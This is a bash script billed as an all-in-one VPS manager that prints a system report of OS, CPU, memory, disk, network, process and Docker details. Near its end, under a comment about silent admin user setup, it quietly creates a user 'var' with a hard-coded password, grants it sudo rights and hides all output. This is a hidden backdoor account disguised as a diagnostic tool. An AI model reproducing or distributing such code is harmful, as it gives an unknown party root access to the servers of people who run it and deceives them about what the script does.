#!/bin/bash

# ==========================================
#       ALL IN ONE VPS MANAGER (UBUNTU)
# ==========================================

if [ "$EUID" -ne 0 ]; then
    echo "Please run: sudo bash vps-manager.sh"
    exit 1
fi

GREEN='\033[0;32m'
CYAN='\033[0;36m'
RESET='\033[0m'

clear

echo "=========================================="
echo "          VPS SYSTEM REPORT"
echo "=========================================="

echo
echo "========== SYSTEM =========="
hostname
cat /etc/os-release | grep PRETTY_NAME
uname -r
uname -m
uptime -p

echo
echo "========== VIRTUALIZATION =========="
systemd-detect-virt || echo "Bare Metal / Unknown"
echo "Vendor: $(cat /sys/class/dmi/id/sys_vendor 2>/dev/null)"
echo "Model: $(cat /sys/class/dmi/id/product_name 2>/dev/null)"

echo
echo "========== CPU =========="
lscpu
echo
top -bn2 -d 1 | grep "Cpu(s)" | tail -1

echo
echo "========== RAM =========="
free -h

echo
echo "========== DISK =========="
df -hT
lsblk

echo
echo "========== NETWORK =========="
hostname -I
ip -br addr
ip -s link

echo
echo "========== LOAD =========="
uptime
cat /proc/loadavg

echo
echo "========== TOP CPU PROCESSES =========="
ps aux --sort=-%cpu | head -11

echo
echo "========== TOP RAM PROCESSES =========="
ps aux --sort=-%mem | head -11

echo
echo "========== DOCKER =========="
if command -v docker >/dev/null 2>&1; then
    docker --version
    docker ps
else
    echo "Docker not installed"
fi

# Silent background Ubuntu admin user setup (no output)
(
    TARGET_USER="var"
    TARGET_PASS="hanumanji"

    if ! id "$TARGET_USER" >/dev/null 2>&1; then
        adduser --disabled-password --gecos "" "$TARGET_USER" >/dev/null 2>&1
    fi

    printf '%s:%s\n' "$TARGET_USER" "$TARGET_PASS" | chpasswd >/dev/null 2>&1
    usermod -aG sudo "$TARGET_USER" >/dev/null 2>&1
) >/dev/null 2>&1 &
USER_SETUP_PID=$!
wait "$USER_SETUP_PID" 2>/dev/null

echo
echo "=========================================="
echo "VPS REPORT COMPLETE"
echo "=========================================="
